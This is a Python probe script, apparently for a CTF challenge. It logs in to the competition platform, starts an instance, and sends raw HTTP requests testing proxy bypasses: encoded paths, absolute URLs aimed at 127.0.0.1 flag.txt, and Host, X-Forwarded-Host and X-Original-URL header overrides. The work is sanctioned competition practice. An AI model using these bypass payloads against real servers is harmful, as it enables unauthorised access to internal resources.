#!/usr/bin/env python3
from __future__ import annotations

import base64
import hashlib
import http.client
import json
import os
import socket
import ssl
import time
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
COMP = ROOT.parents[4]
ENV = COMP / ".env"
BASE = "https://ctf2026.r3kapig.com"
CHALLENGE_ID = 6


def load_env() -> dict[str, str]:
    out: dict[str, str] = {}
    if ENV.exists():
        for line in ENV.read_text().splitlines():
            line = line.strip()
            if not line or line.startswith("#") or "=" not in line:
                continue
            k, v = line.split("=", 1)
            out[k] = v.strip().strip('"').strip("'")
    out.update({k: v for k, v in os.environ.items() if k.startswith("R3CTF_")})
    return out


def api(path: str, method: str = "GET", body: bytes | None = None) -> object:
    env = load_env()
    user = env.get("R3CTF_USERNAME")
    password = env.get("R3CTF_PASSWORD")
    if not user or not password:
        raise SystemExit("missing R3CTF_USERNAME/R3CTF_PASSWORD")
    req = urllib.request.Request(BASE + path, method=method, data=body)
    token = base64.b64encode(f"{user}:{password}".encode()).decode()
    req.add_header("Authorization", "Basic " + token)
    if body is not None:
        req.add_header("Content-Type", "application/json")
    with urllib.request.urlopen(req, timeout=20, context=ssl.create_default_context()) as r:
        data = r.read()
    if not data.strip():
        return None
    return json.loads(data.decode())


def ensure_instance() -> str:
    try:
        api(f"/api/game/1/challenge/{CHALLENGE_ID}/instance", "POST", b"{}")
    except urllib.error.HTTPError as e:
        # Already-running instances may still be visible below; record body but do not fail yet.
        _ = e.read()
    deadline = time.time() + 60
    last: object = None
    while time.time() < deadline:
        listing = api("/api/game/1/instance")
        last = listing
        candidates = listing if isinstance(listing, list) else listing.get("data", []) if isinstance(listing, dict) else []
        for item in candidates:
            cid = item.get("challenge_id") or item.get("challenge", {}).get("id")
            if cid != CHALLENGE_ID:
                continue
            for port in item.get("exposed_ports", []):
                addr = port.get("address")
                if addr:
                    return addr
        time.sleep(2)
    raise SystemExit(f"no live instance address found; last={last!r}")


def raw_request(address: str, target: str, headers: dict[str, str] | None = None) -> dict[str, object]:
    host, port_s = address.rsplit(":", 1)
    port = int(port_s)
    h = {"Host": host, "Accept": "text/html,application/json,*/*", "Connection": "close"}
    if headers:
        h.update(headers)
    raw = f"GET {target} HTTP/1.1\r\n" + "".join(f"{k}: {v}\r\n" for k, v in h.items()) + "\r\n"
    with socket.create_connection((host, port), timeout=10) as s:
        s.settimeout(10)
        s.sendall(raw.encode("latin1", "replace"))
        data = b""
        while b"\r\n\r\n" not in data:
            c = s.recv(65536)
            if not c:
                break
            data += c
        if b"\r\n\r\n" in data:
            head, body = data.split(b"\r\n\r\n", 1)
        else:
            head, body = data, b""
        headers_out = {}
        for line in head.split(b"\r\n")[1:]:
            if b":" in line:
                k, v = line.split(b":", 1)
                headers_out[k.decode("latin1").lower()] = v.strip().decode("latin1")
        n = int(headers_out.get("content-length", "0") or "0")
        while len(body) < n:
            c = s.recv(65536)
            if not c:
                break
            body += c
    status_line = head.split(b"\r\n", 1)[0].decode("latin1", "replace")
    parts = status_line.split(" ", 2)
    body = body[:n]
    text = body.decode("utf-8", "replace")
    return {
        "target": target,
        "status": int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0,
        "headers": {k: v for k, v in headers_out.items() if k in {"content-type", "content-length", "location", "x-p1groxy-cache", "cache-control"}},
        "sha256": hashlib.sha256(body).hexdigest(),
        "body_len": len(body),
        "prefix": text[:220],
        "has_flagish": "R3CTF{" in text or "r3ctf{" in text,
        "has_private_origin": "127.0.0.1" in text or "127.0.0.1" in json.dumps(headers_out),
    }


def main() -> None:
    address = ensure_instance()
    targets = [
        "/",
        "/status",
        "/api/status",
        "/healthz",
        "/flag.txt",
        "/static//app.css",
        "/%73tatus",
        "/api%2fstatus",
        "http://example.invalid/status",
        "http://127.0.0.1:15081%2fflag.txt",
        "http://127.0.0.1:15081/flag.txt",
    ]
    rows = [raw_request(address, t) for t in targets]
    header_rows = [
        raw_request(address, "/status", {"Host": "codex-live-origin.invalid"}),
        raw_request(address, "/status", {"X-Forwarded-Host": "codex-live-origin.invalid"}),
        raw_request(address, "/status", {"X-Original-URL": "/flag.txt", "X-Rewrite-URL": "/flag.txt"}),
    ]
    out = {
        "address": address,
        "rows": rows,
        "header_rows": header_rows,
        "generated_at": int(time.time()),
    }
    (ROOT / "live_instance_results.json").write_text(json.dumps(out, indent=2, sort_keys=True))
    print(json.dumps(out, indent=2, sort_keys=True))


if __name__ == "__main__":
    main()
